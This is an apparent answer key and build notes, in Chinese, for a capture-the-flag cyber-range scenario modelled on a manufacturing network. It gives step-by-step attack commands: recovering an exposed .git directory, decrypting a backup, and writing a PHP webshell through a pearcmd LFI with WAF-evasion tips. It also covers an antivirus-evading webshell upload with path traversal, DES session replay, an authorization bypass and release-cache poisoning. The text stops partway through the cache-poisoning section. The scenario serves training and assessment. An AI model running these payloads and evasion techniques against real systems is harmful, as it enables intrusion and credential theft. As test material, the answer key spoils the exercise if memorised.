# L3 manufacturing v3 — least privilege

当前发布 **3.0.6**：已修复三个蜜罐的启动器执行权限，重建镜像并完成独立冷启动验证；已新增导入 Sysfield，未替换任何现有比赛绑定。详见 [权限修复发布说明](build/leastpriv/PERMISSIONS-3.0.6.md)。

沿用 **3.0.5** 的交互设计：Office、Dev、Core 的资料领取入口只请求比赛方另行下发的本赛题模拟 API token。不是实际交 flag 的平台令牌。Office、Dev、Core 的本版交互代码已构建进镜像；Sysbox 直接使用固定 GHCR manifest digest，不在启动时覆盖源码。见 HONEYPOT-INTERACTION.md。

3.0.4 是全量镜像发布：44 个运行节点全部引用固定 GHCR manifest digest，无须在新 worker 本地构建或导入派生镜像。需兼容的 linux/amd64 Docker/Sysbox 及到 GHCR 和 blob 下载地址的连通性。节点角色、业务代码及权限与 3.0.3 相同。

历史版本 **3.0.4**：三个原生蜜罐请求公开队伍 ID，不请求队伍登录 token；按非空提交返回假线索。见 [HONEYPOT-INTERACTION.md](HONEYPOT-INTERACTION.md)。保留五个真实 flag 与原解题路径；蜜罐仅返回虚构线索。

本目录为权限收敛版本。请先读 [HARDENING.md](HARDENING.md) 和验收报告；下文保留原题业务设计，完整解题尚须重新验收。

# L3-manufacturing-prod-v2 参考答案（1.0.19 WAF 访问流水 2026-11-06）

## WAF 访问流水

1.0.19 通过 HCL 下发 `waf-access.conf` 和幂等启用脚本，沿用已固定的
Tengine 镜像，不需要重新构建或推送镜像。启动时校验 Nginx 配置失败即退出，
不会降级为关闭日志。旧的已发布 revision 不受源码修改影响。

业务入口 HTTP 请求完成后，不采样写入容器内
`/var/log/nginx/field-access.jsonl`，覆盖正常访问、网关 Token/补充规则拒绝、
上游错误及 SafeLine 处理后的最终响应；内部 65443 健康检查仍不记访问日志。
每行 JSON 带请求 ID、时间、源/目的地址、方法、原始 URI、状态、字节数、
耗时和上游状态。不采集认证头、Cookie、网关 Token 或请求/响应正文；URI 查询
参数仍可能包含敏感数据，文件权限为 0640。状态码本身不能证明具体命中了哪条规则。

部署并启动
```sh 
./sysfield scenario up -s L3-manufacturing-prod-v2
```

默认 `build/images.json` 是 pull-only 清单：CLI 先检查本机 Docker 缺失的镜像并匿名拉取，不构建源码镜像、不重新生成 VPN 材料。Sysbox 实际执行节点也会在镜像缺失时按 HCL 的固定引用拉取；若 CLI 与执行节点不在同一台机器，CLI 预拉取不等于执行节点已缓存。执行节点必须能够访问 GHCR 的 registry 和 blob 下载地址。也可单独预拉取：

```sh 
python3 scripts/scenario_images.py campaigns/scenarios/L3-manufacturing-prod-v2
```

全部构建输入仍保留在本目录的 `build/` 中；可选重建清单见 `build/images.source.json`，
本轮固定的 34 个运行时/应用镜像摘要见 `build/release.json`（`published:true`，已推 registry
`ghcr.io/fwhong/cyberfield-l3-manufacturing`，tag 形如 `l3mp2-20261101-rN-<resource>`）。

当前 bundle 版本：**3.0.6**，以 `metadata.yaml` 为准；下文含历史业务设计。历史 1.0.17 revision
为 `sha256:aafca3b9…`（89 文件，answer-key 排除）；
关键镜像：forgeci r12（`2c520344…`）、appslim r9（`2ee759e6…`）、oa r3（`c74e571c…`）。
详细加固轮次见 §13.8–§13.15。

```sh
sh campaigns/scenarios/L3-manufacturing-prod-v2/build/build-all.sh
# 等价：
python3 scripts/scenario_images.py campaigns/scenarios/L3-manufacturing-prod-v2 --manifest build/images.source.json
```

---

## 0. 代号与每轮必须现场提取的值

下面这些值**每轮 apply 都会变**，本文出现的具体值只是本轮示例：

| 代号 | 本轮示例 | 从哪来 |
|---|---|---|
| `<EDGE>` | `10.204.30.2` | 授权书给的初始 IP，:8080 |
| `<TENGINE>` | `10.204.30.3` | `http://<EDGE>:8080/api/links` |
| `<GW_TOKEN>` | `GW-ebd4cb5d…` | P0 备份包解出的 `gw_token.txt` |
| `<DES_KEY>` | `8f575e01` | P0 备份包解出的 `oa-legacy-key.txt` 前 8 字节 |
| `<PID>` | `4` | 门户页（slug `portal`）的 `page_id`，模板 `page-templates/templates.php` 挂在这一页 |
| `<VPN_PW>` | `15227bd9…` | gogs `materials` tag 里的 `svc_backup.auth` |
| `<SESSION_TOK>` | `f8eeba69…` | SMB 取回的 DES 密文解出的 ops_liu 会话令牌 |
| `<TOTP_SEED>` | `MGFNI6KMXAPQRD7H` | OA 交接包 `bastion/totp.seed`（与 wiki 运维页同源） |
| `<CI_BUILD>` | — | dev 段 `.56` 的构建机（无生产路由） |
| `<CI_RELEASE>` | — | dev 段 `.55` / prodacc 段 `.228` 双段的发布机 |
| `<APP1>` | — | prodacc 段 `.226` 的生产应用，只收 `<CI_RELEASE>` 的 22 端口 |
| `<BACKUP_SVC_PW>` | `3237ee60…` | backup 的 `.bash_history` |
| `<DBOLD>` | `10.204.30.234` | 同上 |
| `<CRED_EXPORT_PASS>` | `22243e4323247fb317cd71d7` | db-old `legacy.kms` |

**段内地址是固定偏移**（同段 `/28` 或 `/29` 内的位置不变），本轮实例子网 `10.204.30.0/24`：

```
ext      .2 edge-panel  .3 tengine  .4 news-static  .5 legacy-404  .6 monitor-demo  .7 ovpn
dmz      .18 portal     .19 db-portal .20 supplier  .21 honeypot-dmz .22 clamav-dmz
office   .34 oa .35 db-office .36 sso .37 fileserver .38 ticket .39 wiki .40 honeypot .42 ovpn-office
dev      .50 gogs .51 jenkins .52 langflow .53 nexus .54 honeypot-dev .55 ci-release .56 ci-build
prodsvc  .66 app2 .67 kkfileview .68 bastion .69 metabase .70 db-metabase
core     .82 db-core .83 backup .84 audit-export .85 honeypot-core .87 bastion-core腿
prodacc  .226 app1  .227 jenkins-prodacc腿  .228 ci-release(生产腿)
db       .234 db-old
```

生产链只有两个新节点：`ci-build`（只有 dev 腿，**看不到生产段**）与 `ci-release`
（dev + prodacc 双腿，**唯一持有发布令牌与生产部署密钥的身份**）。`app1:22` 只对
`prodacc` 段内的 `ci-release` 开放，`jenkins-prodacc` 不再承担任何 flag 链。

> 上表里 `ovpn-office`、`bastion-core腿`、`jenkins-prodacc腿` 都是**同一个节点的第二腿**
> （`ovpn` 的 office 侧、`bastion` 的 core 侧、`jenkins` 的 prodacc 侧），不是独立节点。
> 全场景共 **42 个 `sysbox_node`**：36 个选手可达节点 + 6 台 `sl-*` 评测机。

---


## 0.6 漏洞编号对照

**本题的漏洞选型贴着真实 CVE 做，镜像版本钉在受影响区间内。**

| 编号 | 组件 | 性质 | 受影响 / 修复版本 | 场景镜像 |  |
|---|---|---|---|---|---|
| **CVE-2026-52813** | Gogs | 真实。组织名路径遍历 → 篡改 Git Hook → RCE（GHSA-c39w-43gm-34h5，CVSS 10）。**本轮起不作为 flag 3 通路**：hook 机制下线，仅保留为版本背景 | ≤0.14.2 / 0.14.3 | `gogs:0.14.2` |  |
| **CVE-2026-105697** | Langflow | 真实。MCP stdio 配置任意命令 → OS 命令注入（CVSS 9.9） | — | `langflow:1.10.2` |  |
| **CVE-2026-72898** | Metabase | 真实。密码重置流程未认证 SQLi（CVSS 10.0，进 CISA KEV） | 至 x.63.4 / — | `metabase:v0.63.4` |  |
| **CVE-2026-18963** | Keycloak | 真实。密码重置流程账户接管 | — | 设计用 26.7.2（**修复版**，故意打不通的诱饵） |  |
| **CVE-2025-32463** | sudo | 真实。chroot + nss dlopen 提权 | sudo < 1.9.16p3 | `sudo 1.9.16p2` 源码编译 |  |

**另外三个是场景自研的组合缺陷，没有对应 CVE**（设计文档也标注为 `[C1]`/`[C2]`/`[C4]`/`[C5]` 自研）：

- **[V1]** 门户主题外壳：未校验子模板名 `?pagename=` + pearcmd `config-create` 写文件（§3）
- **[C1]** supplier-hub：建项目不滤 `../` + 上传白名单 + move 只验源（§4）
- **[C2]** 办公线：DES 弱加密导出 + 会话重放 + **委托接受缺身份校验**（§5）
- **[C4]** 发布链：缓存键不含发布者/信任级 + 摘要只证完整 + 校验器执行制品脚本（§6）
- **[C5]** 顺序锁（§10）

> flag 2–4 的重构原则：**不新增隐藏 API，而是把"能执行构建""能发布生产""能读生产敏感数据"
> 三种权限拆开**，再让每一段各自缺少一次授权校验。

---

## 1. 环境前置：选手的"接入工作站"

平台给你的是一个接进 `entry` 段的机器（或你自己的机器 + WireGuard）。**从这台机器出发，
`entry → ext` 是唯一一条全协议放通**，其余全丢。本文所有命令都在这台机器上敲。

---

## 2. P0 —— 入口五段线索链（拿网关令牌 + DES key + 提权物料）

### 2.1 只给了一个 IP:port，先摸清面

```bash
curl -s http://<EDGE>:8080/
curl -s http://<EDGE>:8080/api/links     # → 新门户(WAF)地址 + 监控中心
curl -s http://<EDGE>:8080/team.html     # → 团队表，记下"刘维康 1998-07-22"
```

### 2.2 `/.git` 目录直出但没有目录列表

**这是 dumb-HTTP 逐对象取**：先拿 `refs/heads/master`，再按 sha 逐个取 `objects/<前2位>/<后38位>`，
每个对象都是 **zlib 流**。写个脚本遍历 commit → tree → blob 即可还原全部历史。
（本轮 3 个 commit、9 个对象。）

```bash
python3 gitdump.py http://<EDGE>:8080/.git outdir   # 任何等价实现都行
```

历史里有两个关键物：

- `deploy_old.sh` → **旧令牌 `GW-a3f19c8d2b47e096`**（用它过门会被 403 —— 这是"凭据时效"教学点）
- `init_db.py` → **面板弱口令 `ops_nav / Nav@2024`**

### 2.3 用弱口令下载加密备份包，用生日解

```bash
curl -s -X POST -d 'u=ops_nav&p=Nav@2024' http://<EDGE>:8080/admin      # 登录（仅校验口令，无 session）
curl -s -o b.enc 'http://<EDGE>:8080/admin/backup?u=ops_nav'
openssl enc -d -aes-256-cbc -md sha256 -pass pass:19980722 -in b.enc -out b.tgz   # 生日 = 19980722（YYYYMMDD）
tar xzf b.tgz
```

包里三样东西：

| 文件 | 内容 |
|---|---|
| `gw_token.txt` | **`X-GW-Token: GW-<64hex>`** ← 当轮网关令牌 |
| `oa-legacy-key.txt` | 16 字符，**前 8 个 ASCII 字节就是 DES key** |
| `资产导出.csv` | ✅ 2026-10-14 已修复：监控中心地址已渲染为真实 IP（`http://<MONITOR>:3000`）；仅 `旧备份段 10.50.50.0/24 已停用` 一行是**刻意保留的过期拓扑**（与共享盘 network-arch-v1.2 呼应），不是渲染缺陷 |

### 2.4 提权物料

```bash
curl -s -O http://<EDGE>:8080/download/ops-toolkit.tar.gz   # 内含 libnss_woot1337.so.2
```

> ⚠️校正：包内**只有 `.so`**，`woot-usage.txt` 不在包里，是部署在 backup 的 `/home/wsbackup/`。
> 取到 `.so` 后先 `sha256sum` 留档（本轮 `4fe1ea83…`），后面要逐字节核对。

---

## 3. P1 —— 雷池令牌门 + [V1] 门户 RCE

### 3.1 令牌门三态（先验明白再打）

```bash
curl -s -o /dev/null -w '%{http_code}\n' http://<TENGINE>/                                  # 403 无令牌
curl -s -o /dev/null -w '%{http_code}\n' -H 'X-GW-Token: GW-a3f19c8d2b47e096' http://<TENGINE>/  # 403 旧令牌
curl -s -o /dev/null -w '%{http_code}\n' -H "X-GW-Token: <GW_TOKEN>" http://<TENGINE>/       # 200 当轮令牌
```

其它实测边界：

| 形态 | 实测 |
|---|---|
| UA 含 `sqlmap` / `nuclei` / `python-requests` | **403** |
| `?pagename=php://filter/...` | **403** |
| 反引号 `` ` `` 在 query 里 | **403** |
| `?pagename=$(id)` | ⚠️校正：**301**（WP 的 canonical 重定向），不是 README 说的 403 |

### 3.2 [V1]：门户主题外壳的未校验子模板包含 → LFI → 条件 RCE（自研缺陷）

**漏洞本体**：门户主题 `dslan-portal` 的门户页（`page_id=4`，slug `portal`）模板被 seed 指向
`page-templates/templates.php`（`sysbox/files/seed-wp.sql:174`）。这个外壳把 `?pagename=` 直接当"分区模板名"拼进
`include __DIR__ . '/' . $section . '.php'`，没有白名单、没有 `basename()` 归一化，于是 `../` 能穿出主题目录，
把任意 PHP 文件当"分区模板"包含进来。这就是 flag 1 的通关点。

> **校正（本轮修复）**：v1/v2 旧稿把这一步解释成 "WordPress Core CVE-2026-87902 的 `get_page_template()` 路径遍历"。
> 实测在 WP 7.1.1 上不成立：`class-wp-query.php:2215` 会用 `wp_basename()` 把 `pagename` 归一化成最后一段，核心只会找
> `<slug>.php`，穿越链到不了 pearcmd；同时 `page-templates/templates.php` 此前根本不存在（主题只有 `tpl-base.php`），
> page 4 直接落回 `index.php`，所以旧链在 v1 里就已经打不通。本轮按真实机制补回 `templates.php`（330 B 级外壳，
> 默认分区 `home.php`），并把它作为 flag 1 的必经点；`metadata.yaml` 的选型不再引用该 CVE。

**"条件 RCE"的那一半**由场景固化：镜像开 `register_argc_argv=On` + `short_open_tag=On`，query string 会被拆进
`$_SERVER['argv']`；因此把 `/usr/local/lib/php/pearcmd.php` 当模板包含进来后，pearcmd 会把 argv 当命令执行
`config-create`，往任意路径写文件 → RCE。

**第一步：写马。** `../` 原样写或单层 `%2e%2e%2f` 都能过雷池（实测均 200；`php://filter`、反引号会 403）。
payload 必须是**无空格、无 `+`、不含 `<?php`** 的单个 token：`<?=shell_exec($_GET[chr(99)])?>`。

```bash
T='http://<TENGINE>'; TOK='<GW_TOKEN>'
PAY='<?=shell_exec($_GET[chr(99)])?>'
OUT='/var/www/html/wp-content/themes/dslan-portal/page-templates/w.php'
curl -s -g -H "X-GW-Token: $TOK" \
  "$T/?page_id=4&pagename=../../../../../../../usr/local/lib/php/pearcmd&+config-create+/$PAY+$OUT"
# 正文出现 Successfully created default configuration file "<OUT>" 即写成功（本轮 867 B，payload ×13）
```

**第二步：执行。** 同一个 `page_id=4`，`pagename` 指向刚写出的文件名：

```bash
curl -s -g -H "X-GW-Token: $TOK" "$T/?page_id=4&pagename=w&c=id"
# → uid=33(www-data)；输出与 #PEAR_Config 的序列化正文交错，属正常现象
curl -s -g -H "X-GW-Token: $TOK" "$T/?page_id=4&pagename=w&c=cat%20/opt/flags/dmz-flag.txt"   # dmz-flag
```

**必须知道的坑**：

1. **只有 `page_id=4` 会走这个模板**：1 会 301，2/3 是普通页，5+ 404；`pagename` 只在 page 4 的模板上下文里有意义。
2. **穿越深度是 7 层 `..`**：`page-templates` → `dslan-portal` → `themes` → `wp-content` → `html` → `www` → `var` → `/`。
3. **payload 用 `$_GET[chr(99)]`，不要写 `$_GET[c]`**：PHP 8 下 `c` 是未定义常量，直接致命错误（页面显示 "critical error"，很容易误判成链子失效）。
4. **写出的 `w.php` 里 payload 出现 13 次**（每个 PEAR config key 一次），响应里会重复 13 段输出；一次性守卫只能压住副作用，压不住重复输出。
5. **命令里的空格写 `%20`**（`c=id%20-a` 会作为单个参数交给 shell）；字面 `+` 会被 pearcmd 当参数分隔符，不能用。
6. **写文件目标放主题目录内**（`page-templates/` 对 www-data 可写，实测可写），否则包含不到。

---

## 4. [C1] —— supplier-hub：上传 × 穿越 × move（**无 CVE**，自研三缺陷）

从门户（dmz 段内）打 supplier：

```bash
curl -s http://<SUPPLIER>:8080/api/ping      # {"layer":"flask","svc":"supplier-hub"}
```

**三个 API 全部无鉴权**，`/login` 是摆设。

### 4.1 缺陷① 建项目不滤 `../`

```bash
curl -s -X POST -H 'Content-Type: application/json' \
  -d '{"project_name":"../../../../../tmp/c1probe"}' http://<SUPPLIER>:8080/api/project/create
# → {"ok":true,"path":"/srv/share/projects/../../../../../tmp/c1probe"}
```

### 4.2 缺陷② 上传只白名单扩展名，落 quarantine

```bash
# 变形马（必须过 ClamAV）
echo '<你的base64>' | base64 -d > /tmp/p.jpg
curl -s -F file=@/tmp/p.jpg http://<SUPPLIER>:8080/api/file/upload
# → {"objid":"<id>","staged":"/srv/quarantine/<id>"}
```

**ClamAV 检疫实测口径**（这是**唯一确定性阻断**，正负向都验过）：

| 载荷 | 结果 |
|---|---|
| `<?php system($_GET[chr(99)]); ?>` | **422** `{"err":"quarantine rejected","verdict":"FOUND:WS.PHP.SystemGet.UNOFFICIAL"}`，文件被移入 `/srv/isolated`，发布位 404 |
| `<?php $f="sys"."tem"; $f($_GET["c"]); ?>` | **CLEAN** → 发布成功 → 可执行 |

> 这是**有限签名集**的自然结果，不构成免杀承诺。可变函数形态当前不在 `webshell.ndb` 里。

### 4.3 缺陷③ move 只验源路径，dst 不校验

```bash
curl -s -X POST -H 'Content-Type: application/json' \
  -d '{"src":"/srv/quarantine/<id>","dst":"/var/www/html/static/p.php"}' \
  http://<SUPPLIER>:8080/api/file/move
```

⚠️ `dst` 指向 `/var/www/html/static/` 就是**发布 sink**（Apache 给这个目录挂了 PHP handler）。
`dst` 里带 `../` 也能穿。

### 4.4 拿到 supplier 立足点

```bash
curl -s 'http://<SUPPLIER>:8080/static/p.php?c=id'    # → uid=33(www-data)
```

---

## 5. B 线 —— VPN → 办公段 → [C2] 会话重放 → 越权维护授权（200 分）

### 5.1 跨段唯一例外：supplier → gogs

```bash
# 从 supplier 上（或任何能到 gogs:3000 的 dmz/dev 主机）
curl -s http://<GOGS>:3000/opsadmin/ops-scripts/raw/materials/vpn/svc_backup.auth
curl -s http://<GOGS>:3000/opsadmin/ops-scripts/raw/materials/vpn/svc_backup.ovpn
```

**注意用 `materials` 这个 tag，不要用 master** —— master 是可写分支，发布物料以不可变 tag 为准；
这条"只信任 tag"的习惯在 §6 会再用一次（但那一次缓存里没有来源，所以仍然能被顶掉）。

### 5.2 拨 VPN

```bash
openvpn --config svc_backup.ovpn --cd .        # 会自动读同目录的 svc_backup.auth
# → Initialization Sequence Completed，下发 office /28 路由
```

**正/负向实测**（定向都验过）：

| 目标 | 结果 |
|---|---|
| oa:80 / wiki:80 / fileserver:445,80 / ticket:80 / sso:8080 / honeypot-office:22 | **OPEN** |
| dev gogs:3000 / prodsvc kkf:8012 / core backup:22 / dmz portal:80 | **DROP** |
| 段内不该开的：oa:3306 / wiki:3306 | **DROP** |

⚠️ 注意 `office` 段**没有路由器腿**——它是物理级隔离，不拨 VPN 根本进不去。

### 5.3 [C2] 三材料（第三件已降级为审计噪音）

**材料1 密文**（SMB 匿名读）：

```bash
smbclient //<FILESERVER>/exchange -N -c 'recurse ON; prompt OFF; mget *'
# → oa_maintenance/session_export_0930.sql（Base64 的 DES-CBC 密文）
```

顺手把 `//<FILESERVER>/public` 也拉下来：

- `运维交接文档.txt` → **真线索**：`readonly_bastion / R3ad0nly!2026`（后面 §8 用）
- `各系统账号密码一览.txt` → **蜜标（假凭据）**
- `network-arch-v1.2.txt` → 过期拓扑（`10.50.50.0/24` 这种，别信）

**材料2 钥匙**：`oa-legacy-key.txt` 前 8 个 ASCII 字节（DES 密钥）。

**材料3 值班表**：`curl -s 'http://<WIKI>/?w=duty'`。

> 🔁 **本轮设计变更**：旧版把"必须在 ops_liu on_duty=1 的窗口内重放"当作门槛，
> 教的是"等状态刷新"。本轮把门槛从**时间竞争**移到**授权判定**：
> 会话重放**在任何窗口都成功**（服务端不再拿值班状态决定是否认这个会话），
> 值班表只作为审计背景保留。flag 2 的真正卡点在 §5.5 的委托接受。

### 5.4 解密 + 重放：拿到的是"普通办公身份"

```bash
KEY=$(head -c 8 oa-legacy-key.txt)
base64 -d session_export_0930.sql > se.enc
openssl enc -d -des-cbc -K $(printf '%s' "$KEY" | od -An -tx1 | tr -d ' \n') \
  -iv 0000000000000000 -provider legacy -provider default -in se.enc
# → INSERT INTO sessions VALUES ('<SESSION_TOK>','ops_liu',…)
```

重放（在线/离线窗口都可，这就是校准点）：

```bash
curl -s -H "Cookie: remember=<SESSION_TOK>" 'http://<OA>/?p=personal'
# → {"user":"ops_liu","notes":["凭据与交接材料已迁至维护交接归档（?p=handover）"]}

curl -s -o /dev/null -w '%{http_code}\n' -H 'Cookie: remember=deadbeef' \
  'http://<OA>/?p=personal'      # 401
```

**这个身份本身不带 office-flag**。旧版在这里直接回显 flag，等于"重放即得分"；
现在 ops_liu 只是 `ops` 组的一个普通办公账号，能读自己的工单、委托和公告，
**既没有维护授权，也没有导出交接包的资格**。

### 5.5 [C2 核心] 受理入口只做 UI 门禁，服务端不校验受理人

用重放出来的会话看自己的业务面（都是正常入口，无隐藏 API）：

```bash
curl -s -H "Cookie: remember=<SESSION_TOK>" 'http://<OA>/?p=tickets'
# → T-2026-0917「旧备份段下线：账号与交接包移交」（ops_liu 发起），事件里写着：
#    "已发起维护授权单 D-4417，受理人 王运维（ops_wang），范围 backup-decommission；
#     受理后凭授权导出交接包。"
# → T-2026-0930「值班交接」（ops_wang 发起）：
#    "授权单 D-4560 已指派给 刘维康（ops_liu）。"

curl -s -H "Cookie: remember=<SESSION_TOK>" 'http://<OA>/?p=delegations'
# → D-4417  ops_liu → ops_wang  backup-decommission  accepted=0  未过期   [受理按钮：无]
# → D-4560  ops_wang → ops_liu  oa-maintenance      accepted=0  未过期   [受理按钮：有]
```

**这一步要的是授权分析，不是撞单号**。页面上的 `$canAccept` 只对"被指派的人本人"
渲染受理按钮（未 accepted、未过期、`delegatee === 当前登录者`），所以重放身份 `ops_liu`
看到的是 **D-4560 有按钮、D-4417 没按钮**——UI 层是对的，D-4560 也正是"看着像正事"的诱饵
（范围 `oa-maintenance`，只对得上诱饵包 H-1）。真正的缺陷在服务端：`?p=accept` 的 POST
处理器只校验"单存在、未接受、未过期、工单 active、范围与工单一致"，
**既不比对 `delegatee == 当前登录者`，也不比对发起人**，授权行直接 `REPLACE` 到**调用者**名下。
于是越过 UI、直接 POST 那张"没按钮"的单即可：

```bash
curl -s -i -H "Cookie: remember=<SESSION_TOK>" -X POST \
  --data 'id=D-4417' 'http://<OA>/?p=accept'
# → 200 {"ok":true,"scope":"backup-decommission","expires":"..."}
# 再查 ?p=delegations：D-4417 accepted=1，并已生成本人的 backup-decommission 授权

curl -s -H "Cookie: remember=<SESSION_TOK>" 'http://<OA>/?p=tickets'
# → T-2026-0917 的交接包 H-2 变成可导出
```

> 缺陷边界（2026-10-28 复现环境实测）：用与委托毫无关系的 `fin_chen` 会话 POST 临时行
> `D-4419`，同样 200，`maintenance_grants` 落的是 `fin_chen` 一行、`delegatee` 仍是
> `ops_wang`——不是"同组弱校验"，而是**完全没有身份绑定**。`D-4419` 是临时验证行，
> 不在种子里；正式一轮只有 `D-4417`（必经）与 `D-4560`（诱饵）两张。

导出交接包（office-flag 就在这里）：

```bash
curl -s -H "Cookie: remember=<SESSION_TOK>" \
  'http://<OA>/?p=handover&id=H-2' -o h2.tgz    # gzip 附件 handover-H-2.tar.gz
tar tzf h2.tgz
# → handover-H2/README.txt
#    handover-H2/credentials/maintenance.txt   ← 交接校验值 = office-flag（200 分）
#    handover-H2/bastion/readonly-bastion.txt  ← wsbackup / R3ad0nly!2026
#    handover-H2/bastion/totp.seed             ← 堡垒机 TOTP 种子
#    handover-H2/bastion/使用说明.txt
```

**负向矩阵**（同一会话，均已实测）：

| 请求 | 期望 |
|---|---|
| `?p=handover` 无 Cookie | 401 |
| `?p=handover&id=H-99` | 404 |
| `?p=handover&id=H-1`（范围 oa-maintenance，未授权） | 403 `maintenance scope required` |
| `?p=handover&item=H-2`（参数名写成 `item`） | 404 `no such handover item` —— 只有 `id` 生效 |
| `?p=accept` 用 GET | 405 |
| 重复接受 D-4417 | 403（已接受） |
| `?p=accept` 提交 D-3902（已过期） | 403 |
| `?p=accept` 提交 D-4560（可见诱饵） | 200，`scope=oa-maintenance`；只解锁诱饵包 H-1 |
| `?p=accept` 替别人接单（当前登录者既非发起人也非受理人） | 200，授权记到调用者名下（缺陷边界） |

> 可恢复性（2026-10-31 实测）：先接诱饵 `D-4560`（`oa-maintenance`）再接真实的 `D-4417`，两条授权按 `(username, scope)` 各存一行、并存不覆盖，H-2 仍可正常导出；导出交接包**不消耗**授权，重复导出照样 200。所以走错一步不用重开实例——这也是可以反复演练的原因。

> 线索来源刻意做成"业务顺序"：工单时间线只给单号 → 委托页给范围与受理人 →
> 接受页才生效。**不允许**靠遍历 `D-xxxx` 撞出来（单号只出现在自己的业务记录里）。

### 5.6 交接包里的 TOTP 种子与 wiki 同源校验

交接包里的 `totp.seed` 应与 wiki 运维空间页显示的一致（同一轮、同一 `ROOT_SEED`）：

```bash
# 仅作为交叉校验：wiki 需要的是 SSO 会话，不是 OA 的 remember cookie
curl -s -H "Cookie: remember=<SESSION_TOK>" 'http://<OA>/?p=portal'
# → {"ticket":"<T>","wiki":"http://<WIKI>/sso/login"}
curl -s -c wj -b wj "http://<WIKI>/sso/login?ticket=<T>"
curl -s -b wj 'http://<WIKI>/?w=totp'
# → {"seed":"<TOTP_SEED>"}   16 字符 base32，与手交包内 totp.seed 逐字节相同
```

> 三处展示（OA 交接包、wiki 运维页、bastion `/etc/bastion/totp.seed`）必须同源；
> 这是本轮修过的一个真实缺陷（bastion 分支曾用另一套派生），别再按旧答案猜种子。

---

## 6. A 线 —— [C4] 产物缓存污染（300 分）

flag 3 考的是**一件事**：受信制品已经在缓存里，普通注册用户还能不能把它顶掉。
发布通道确实拆成了两台机器、两套令牌、一份固定发布清单，但**缓存键只有"组件名 + 版本"**，
没有发布者/仓库/commit/信任级这一维，写入又是 last-write-wins，
于是"清单内的组件被他人用同版本重写"这条路径完全敞开；下游按同一个键取件，
只校验"传过来的字节与随包摘要一致"（自洽），不校验来源，随后以 `release` 身份执行制品里的脚本。

> 这条主线只有一个攻击点：**缓存件无来源校验 + 下游按 `component@version` 取件**。
> 标签解析、令牌分离、`/decisions` 台账都是背景（§6.2），不是考点，别在这里绕。

### 6.1 注册 + 拿 API token

Gogs 开放注册、无验证码（正常业务入口，不是隐藏面）：

```bash
# 注册
curl -s -X POST -H 'Content-Type: application/json' \
  -d '{"username":"<U>","email":"<U>@mail.local","password":"<P>"}' \
  http://<GOGS>:3000/api/v1/users   # 或在网页 /user/sign_up
# 登录后建 token（页面只显示一次明文）
curl -s -X POST -u '<U>:<P>' -H 'Content-Type: application/json' \
  -d '{"name":"ci"}' http://<GOGS>:3000/api/v1/users/<U>/tokens
# → {"sha1":"<TOK>"}   注意：某些页面列出的是 sha1 摘要，明文只在这里出现
```

> 旧答案里"组织名 `..` 穿越 → git hook RCE"的通路已整体下线：
> Gogs 已升级，hook 相关配置项移除，`hook-watchdog` 不再存在。
> **flag 3 现在没有任何 CVE，是自研发布链的三处设计缺陷。**

### 6.2 发布通道的真实形状（先读业务文档，别猜）

线索在 Gogs 的 `opsadmin/ops-runbook` 仓库（`ops-runbook.md` 的
「发布通道（2026 起）」一节）与基线组件 `opsadmin/dashboard` 的
`releases/2.4.1.md`。归纳：

| 角色 | 节点 | 网络 | 权限 |
|---|---|---|---|
| 构建机 | `ci-build`（dev .56） | 只有 dev 腿 | 轮询 Gogs 公开 API，构建后**只能写缓存**（`X-Build-Token`） |
| 发布机 | `ci-release`（dev .55 + prodacc .228） | 双腿 | **读缓存**（`X-Release-Token`）、持有 dev-flag、持有生产部署密钥 |
| 缓存 | `ci-release:9000` | 仅 dev/office 可入 | `PUT /artifacts/<component>/<version>` 写；`GET` 需 release 令牌；`GET /decisions` 匿名可读 |

构建机每 60s 扫一次公开仓库与最新 commit：仓库根有 `VERSION` 就取它当版本号，
有 `.forgeci/build.sh` 就跑它，然后把 `dist/`（没有则整棵树）打成 tar.gz，
**以 `component=<仓库名>、version=<VERSION>` 为键**写入缓存。

发布机每 60s 扫一次标签：认 `^rel/([a-z0-9][a-z0-9._-]{0,63})-([0-9A-Za-z][0-9A-Za-z._-]{0,63})$`
（**贪心**，最后一个 `-` 之后才是版本号），按 `component=<第一段>、version=<第二段>`
取制品，校验 `X-Artifact-Digest`（sha256）后解包，再执行**可信的**
`/opt/ci/validate.sh`；该脚本在制品目录里执行**制品自带的 `release-check.sh`**
（以 `release` uid）。

> 背景（**非考点**）：标签正则贪婪，`rel/dashboard-2.4.1-extra` 会被解析成
> `component=dashboard-2.4.1、version=extra`，取件 404。这说明标签里的 component 只是"声称"；
> 但本题不在这上面做文章——通关只需让**缓存键**落到清单内的 `dashboard@2.4.1`（§6.3）。

**受理面（发布机按固定清单放行）**：`ci-release` 上有一份运维维护的发布清单
`/opt/ci/release-components.json`（`root:root 0444`，`-manifest` 默认指向它），
内容是"组件名 + 版本 + channel + owner"的固定条目，当前只有一条：

```json
{"dashboard": {"2.4.1": {"channel": "prod", "owner": "opsadmin"}}}
```

发布机扫到 `rel/` 标签后**先查清单**：没有条目 → `不受理`（不取制品、不解包、不执行，
只留一条判定记录）；有条目 → 继续取制品、校验摘要、解包、执行制品里的 `release-check.sh`。
清单**按"组件名 + 版本"受理，不看提交者是谁**——这正是可被顶掉的地方（§6.3）。
清单文件缺失时发布机 **fail-closed**（一条都不受理，日志写明原因）。

判定留痕：每次判定写入 `/var/lib/artifact-cache/release-decisions.jsonl`（cache 角色数据目录）（`不受理` / `受理` / `校验失败` /
`通过校验`，含 repo、tag、component、version、commit、digest、artifact_source——**制品实际来源**，
即最后写入该缓存键的仓库@提交，与标签指向可能不同），缓存服务的 HTTP 面提供只读视图：

```bash
curl -s http://ci-release:9000/decisions     # 匿名可读，最新在前（JSON）
```

所以"清单外版本能不能跑"**不需要猜**：打一个 `rel/dashboard-2.4.4`，`/decisions` 里就会出现
`verdict=不受理 reason=组件不在发布清单内`；清单内的 `dashboard@2.4.1` 才会继续走后面那些步骤。

### 6.3 缺陷：缓存键不含"来源"，可信制品被同名同版本覆盖

**先看基线（这里本来就有一份可信制品）**：整套起场后，构建机把 `opsadmin/dashboard` 的
`rel/dashboard-2.4.1` 正常构建并入库，缓存里因此有一条**受信**记录：

| 键 | publisher | commit | size | digest |
|---|---|---|---|---|
| `dashboard/2.4.1` | `opsadmin/dashboard` | `a3fc44d8…` | 1315 B | `sha256:c212ff88…` |

`GET /decisions` 里对应一条 `verdict=通过校验`（r5 实测）。也就是说：**这不是"空缓存里塞假货"，
而是"真货已经在架子上，被同键覆盖"** —— 这才是"污染"。

三处叠加，缺一不可：

1. **缓存键 = 组件名 + 版本号**，不含发布者、仓库、commit、信任级；PUT 直接 `rename` 覆盖，
   同键 last-write-wins；
